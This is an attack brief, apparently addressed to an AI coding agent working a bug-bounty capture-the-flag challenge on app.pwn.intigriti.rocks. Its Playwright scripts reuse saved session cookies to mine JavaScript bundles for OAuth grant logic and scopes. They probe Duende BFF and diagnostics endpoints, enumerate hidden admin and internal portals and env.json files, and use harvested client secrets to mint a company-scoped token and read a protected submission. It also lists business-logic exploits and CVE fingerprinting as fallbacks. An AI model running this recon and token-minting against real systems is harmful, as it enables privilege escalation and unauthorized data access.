# Pass 44 — The Live Path Hunt

**Target:** `app.pwn.intigriti.rocks` flag `FLAGPROJECT-MSH5B19R` (€51,337)
**Branch:** `claude/jsonrpc-relay-resilience-yhzj9q`
**Predecessor:** Pass 43 concluded `z$$1() === false` makes password-grant unreachable.
**User rejected that conclusion.** This pass pursues both tracks in parallel.

---

## Why pass 43's finding doesn't close the case

Pass 43 traced `z$$1()` back to `function z$(){return!1}` in `chunk-BR6pB4C3` and called it Angular `isDevMode()`. Three reasons that isn't the end:

1. **No one ships dead critical code by accident.** A password-grant block that mints a 14-scope token including `company_api` is *not* leftover devtooling — it's load-bearing somewhere. The bundler left it in the output because the gate is called *dynamically*; a `isDevMode()` call would normally be folded to a static branch by `@angular/compiler-cli`'s build-time optimizer. If the bundler couldn't fold it, either it's NOT `isDevMode`, or it's called from a context the optimizer couldn't prove dead.
2. **The gate might have multiple exports or multiple call sites.** Pass 43 traced ONE chain: `main.js` → `z$$1` → `ha` → `z$` (chunk-BR6pB4C3). But chunks can re-export under multiple names, and `loadAccessToken()` might not be the only caller.
3. **Even if password-grant IS dead, the `company_api` scope is requested by SOMETHING.** The 14-scope string exists in the bundle because some live code path uses it. Find THAT path.

---

## Phase 1 — Re-verify the gate (is `z$()` really unreachable?)

Open a Playwright browser authed with the saved researcher session cookies (from `/home/ubuntu/intigriti-pwn-creds/`), navigate to `https://app.pwn.intigriti.rocks/researcher/`, then do the work inside page.evaluate — bypasses the proxy and avoids mangling the bundle with curl escapes.

```python
import asyncio, re
from playwright.async_api import async_playwright

async def main():
    async with async_playwright() as p:
        ctx = await p.chromium.launch_persistent_context(
            user_data_dir="/tmp/pw-44",
            headless=True,
            proxy=None,
        )
        page = await ctx.new_page()
        # Load cookies you've been using in earlier passes.
        await page.goto("https://app.pwn.intigriti.rocks/researcher/")

        # 1A. Fetch main bundle + ALL chunks the HTML shell lists
        shell = await page.content()
        chunk_refs = re.findall(r'(chunk-[A-Za-z0-9_-]+|main-[A-Z0-9]+|polyfills-[A-Z0-9]+)\.js', shell)
        chunks = sorted(set(chunk_refs))
        print("CURRENT CHUNKS:", chunks)

        # 1B. For each chunk, grep for ALL uses of the gate name and its aliases
        # AND for ALL functions whose body is `return !1` or `return false`
        for c in chunks:
            body = await page.evaluate(f"""
                async () => {{
                    const r = await fetch('/researcher/{c}.js', {{credentials: 'include'}});
                    return await r.text();
                }}
            """)
            # Dump all one-line false-returning functions (gate candidates)
            for m in re.finditer(r'function\s+([A-Za-z_$][A-Za-z0-9_$]*)\s*\(\s*\)\s*\{\s*return\s*!?[01];?\s*\}', body):
                print(f"  {c}: false-returning: {m.group(0)}")
            # Dump all one-line TRUE-returning functions too — that'd be the real gate
            for m in re.finditer(r'function\s+([A-Za-z_$][A-Za-z0-9_$]*)\s*\(\s*\)\s*\{\s*return\s*!?[01];?\s*\}', body):
                if '!0' in m.group(0) or 'return 1' in m.group(0) or 'return true' in m.group(0):
                    print(f"  {c}: TRUE-returning: {m.group(0)}")
            # Dump every import line referencing z$, iB, iD (the gate aliases we've seen)
            for alias in ['z$', 'iB$', 'iD$', 'ha', 'kr']:
                for m in re.finditer(rf'[,{{(\s]{re.escape(alias)}(?:\$\d+)?\s*(?:as\s+[A-Za-z_$0-9]+)?', body):
                    print(f"  {c}: alias {alias}: {m.group(0)!r}")

        # 1C. Find EVERY `grant_type` string in EVERY chunk
        # (password / client_credentials / authorization_code / refresh_token / token-exchange / jwt-bearer)
        for c in chunks:
            body = await page.evaluate(f"""
                async () => (await fetch('/researcher/{c}.js', {{credentials:'include'}})).text()
            """)
            for grant in ['password', 'client_credentials', 'authorization_code', 'refresh_token',
                          'urn:ietf:params:oauth:grant-type:token-exchange',
                          'urn:ietf:params:oauth:grant-type:jwt-bearer']:
                for m in re.finditer(rf"grant_type['\"]?\s*,?\s*['\"]{re.escape(grant)}", body):
                    print(f"  {c}: grant_type={grant} at offset {m.start()}")

        # 1D. For EACH callsite of `loadAccessToken` or `/connect/token`, print 500 chars of context
        for c in chunks:
            body = await page.evaluate(f"""
                async () => (await fetch('/researcher/{c}.js', {{credentials:'include'}})).text()
            """)
            for m in re.finditer(r'/connect/token', body):
                print(f"\n  === {c} @ {m.start()} ===")
                print(body[max(0, m.start()-500):m.end()+200])

        await ctx.close()

asyncio.run(main())
```

**What you're looking for:**
- A TRUE-returning function (hardcoded `return !0` or `return 1`) that gates a token-mint — THAT's the live replacement.
- A second alias of the same gate function (e.g., `z$ as ha, z$ as kg, z$ as xt`) exported under DIFFERENT names — meaning different call sites test the same gate.
- A `grant_type` other than `password` being POSTed to `/connect/token` with `company_api` in scope.
- A `/connect/token` POST that uses a *different* gate (not `z$$1`) but requests the same 14 scopes.

---

## Phase 2 — The `company_api` scope string: who else wants it?

The 14-scope string in the dead block is `"user_api core_api company_api groups_api feature_api support_api configuration_api communication_api external_integrations_api researcher_profile_api researcher_external_api_platform invoice_api baselinescanner_api ai_agents_api"`. Any other code location that constructs a string with `company_api` in it is the alternate path.

```python
# Inside the same page context:
for c in chunks:
    body = await page.evaluate(f"async()=>(await fetch('/researcher/{c}.js',{{credentials:'include'}})).text()")
    # Every occurrence of "company_api" in the bundle
    for m in re.finditer(r'company_api', body):
        snippet = body[max(0, m.start()-200):m.end()+200]
        print(f"\n  === {c} @ {m.start()} ===")
        print(snippet)
    # Every occurrence of "ai_agents_api" (live agents backend scope)
    for m in re.finditer(r'ai_agents_api', body):
        snippet = body[max(0, m.start()-200):m.end()+200]
        print(f"\n  === {c} ai_agents @ {m.start()} ===")
        print(snippet)
```

**Expected hits:**
- The dead password-grant block (one place).
- A scope config for an `OidcSecurityService` config object with `scope: '...'` (the live OIDC config).
- A silent-renewal URL builder (`/connect/authorize?response_type=code&scope=...`) — this is the most likely live replacement.
- A WebSocket connection builder that passes scopes as query params.

**If you find the live `scope: '...'` string, trace up to the `OidcSecurityService` config object and print it in full.** That object has `authority`, `clientId`, `redirectUrl`, `scope`, `responseType`, and crucially `useRefreshToken`. If it includes `company_api` in its scopes, the BFF is ALREADY issuing researcher-session tokens with company scope and we can extract one.

---

## Phase 3 — BFF `/user` with REAL cookies

Pass 43 hit `/researcher/bff/user` unauthed. Retry with the live session cookies — Duende BFF's `/user` returns the claims of the current session, and one of those claims is often `access_token` or `access_token_expiration` (configurable via BFF options).

```python
resp = await page.evaluate("""
    async () => {
        const r = await fetch('/researcher/bff/user', {
            credentials: 'include',
            headers: {'X-CSRF': '1'}
        });
        return {status: r.status, body: await r.text()};
    }
""")
print("bff/user:", resp)

# Also try with the dashed header seen in the bundle
resp2 = await page.evaluate("""
    async () => {
        const r = await fetch('/researcher/bff/user', {
            credentials: 'include',
            headers: {'X-CSRF-TOKEN': '1'}
        });
        return {status: r.status, body: await r.text()};
    }
""")
print("bff/user (dashed):", resp2)

# Duende BFF may also expose: /bff/diagnostics (dev-only but WORTH trying),
#   /bff/backchannel, /bff/silent-login, /bff/silent-login-callback
for ep in ['bff/diagnostics', 'bff/backchannel', 'bff/silent-login',
           'bff/silent-login-callback', 'bff/login', 'bff/logout',
           'bff/anti-forgery', 'bff/schemes', 'bff/claims']:
    r = await page.evaluate(f"""
        async () => {{
            const r = await fetch('/researcher/{ep}', {{credentials:'include'}});
            return {{status: r.status, body: (await r.text()).slice(0, 2000)}};
        }}
    """)
    print(f"  {ep}: status={r['status']}")
    if r['status'] not in (0, 404) and r['body']:
        print(f"    body: {r['body'][:500]}")
```

**If `/bff/user` returns the session's `access_token`** — and some BFF configs do when `IncludeAccessToken=true` — that token might already have `company_api` scope. Fetch the flag immediately with it.

---

## Phase 4 — Hidden portals besides `/researcher/`

The 7 roles were RESEARCHER, COMPANY, TRIAGE, SUPPORT, REWARD_SYSTEM, BOT, DEVELOPER. Only `/researcher/` has been mapped as a Duende BFF frontend. Others might be deployed on the same host with their own BFF scheme, their own OIDC client, and — critically — their own scopes.

```python
portals = ['admin', 'support', 'triage', 'company', 'developer', 'bot',
           'reward-system', 'reward_system', 'rewards',
           'manager', 'operator', 'ops', 'internal',
           'embedded', 'iframe', 'widget',
           'console', 'dashboard', 'portal', 'agent', 'agents']

for portal in portals:
    r = await page.evaluate(f"""
        async () => {{
            const r = await fetch('/{portal}/', {{credentials: 'include'}});
            return {{status: r.status, length: (await r.text()).length, headers: Object.fromEntries(r.headers)}};
        }}
    """)
    print(f"  /{portal}/: {r['status']} len={r['length']}")
    # Also try /env.json under each portal
    r2 = await page.evaluate(f"""
        async () => {{
            const r = await fetch('/{portal}/assets/config/env.json', {{credentials:'include'}});
            return {{status: r.status, body: (await r.text()).slice(0, 2000)}};
        }}
    """)
    if r2['status'] == 200:
        print(f"    ENV FOUND /{portal}/: {r2['body']}")
```

**Red-flag any portal that returns a different `length` than `/researcher/`** — that's a distinct SPA shell with its own OIDC config.

---

## Phase 5 — Lazy-loaded chunks the shell doesn't list

Angular Router supports `loadChildren: () => import('./feature.module')`. Those chunks aren't referenced in the index.html shell — they load only when the user navigates to that route. If the password-grant logic is behind a lazy-loaded "Agents" or "Integrations" route, we need to trigger the route.

```python
# Parse main.js for every `import('./...')` or `import('chunk-...')`
main_body = await page.evaluate("async()=>(await fetch('/researcher/main-OTFEADOZ.js',{credentials:'include'})).text()")
dyn_imports = re.findall(r"""import\s*\(\s*["']([^"']+)["']\s*\)""", main_body)
print("Dynamic imports:", sorted(set(dyn_imports)))

# Also parse Angular route config — look for `path: 'xxx'` AND a nearby `loadChildren` or `component`
route_hits = re.findall(r"""path:\s*["']([^"']*?)["'][^}]{0,200}?(loadChildren|component)""", main_body, re.DOTALL)
print("\nRoutes:")
for path, kind in route_hits:
    print(f"  {kind}: /{path}")

# For each promising route, navigate the browser to it and observe network traffic
for route in ['agents', 'integrations', 'external-api', 'api-keys', 'developer',
              'webhooks', 'settings/integrations', 'settings/api', 'tokens']:
    responses = []
    def handle_response(r):
        if '.js' in r.url and 'chunk' in r.url:
            responses.append(r.url)
    page.on('response', handle_response)
    try:
        await page.goto(f"https://app.pwn.intigriti.rocks/researcher/{route}",
                        wait_until='networkidle', timeout=10000)
    except Exception as e:
        print(f"  /{route}: {e}")
    page.remove_listener('response', handle_response)
    print(f"  /{route} loaded chunks: {responses}")
```

**Any new chunk URL that wasn't in the shell** is a lazy chunk. Fetch and grep it for `grant_type` and `company_api`.

---

## Phase 6 — If any phase lights up, mint-and-fetch IMMEDIATELY

If Phase 1-5 produces a live token-mint config (`clientId`, `scope`, `authority`, grant type), construct the request and fetch the flag in the same browser session — no cross-tenant race, just a direct read:

```python
# Template: substitute from whatever Phase 1-5 revealed
flag = await page.evaluate("""
    async () => {
        // Example: if live config uses client_credentials
        const tokenResp = await fetch('https://login.pwn.intigriti.rocks/connect/token', {
            method: 'POST',
            headers: {'Content-Type': 'application/x-www-form-urlencoded'},
            body: new URLSearchParams({
                grant_type: '<<from phase 1>>',
                client_id: '<<from phase 1>>',
                client_secret: '<<from phase 1>>',
                scope: 'company_api'  // or whatever company scope is live
            })
        });
        const tok = (await tokenResp.json()).access_token;
        if (!tok) return {err: 'no token', tokenResp: await tokenResp.text()};
        const flagResp = await fetch(
            'https://api.pwn.intigriti.rocks/external/company/v2.1/submissions/FLAGPROJECT-MSH5B19R',
            {headers: {Authorization: 'Bearer ' + tok, 'X-Intigriti-Username': 'treyky'}}
        );
        return await flagResp.text();
    }
""")
print("FLAG:", flag)
```

Write the flag string ONLY to `/tmp/claude-0/.../scratchpad/flag.txt` — never into the repo.

---

## Fallback: if ALL of the above dead-ends

Honestly report back what each phase found. The three remaining avenues at that point:
- **Business-logic exploit** on the researcher SUBMIT endpoint with FLAGPROJECT in-scope — would cost LCFAL1ZA slot
- **Known-version CVE** on Duende IdentityServer, YARP, or the Nest.js agents backend — needs version fingerprinting first (`Server`/`X-Powered-By` headers, error response bodies)
- **Fresh read of the challenge brief** at `/api/core/public/programs/flagproject/challengeoclock` — have we been chasing the wrong target?

---

## Operational

- Branch: `claude/jsonrpc-relay-resilience-yhzj9q`
- Rate: 1 req / 2.5s minimum; backoff on any 429/5xx
- Headers: all API requests carry `X-Intigriti-Username: treyky`
- Cookies: use the saved session from `/home/ubuntu/intigriti-pwn-creds/`
- Flag STRING → local scratch only; non-RUM AWS creds → local scratch only; everything else commits
- When done, paste results verbatim into the next message
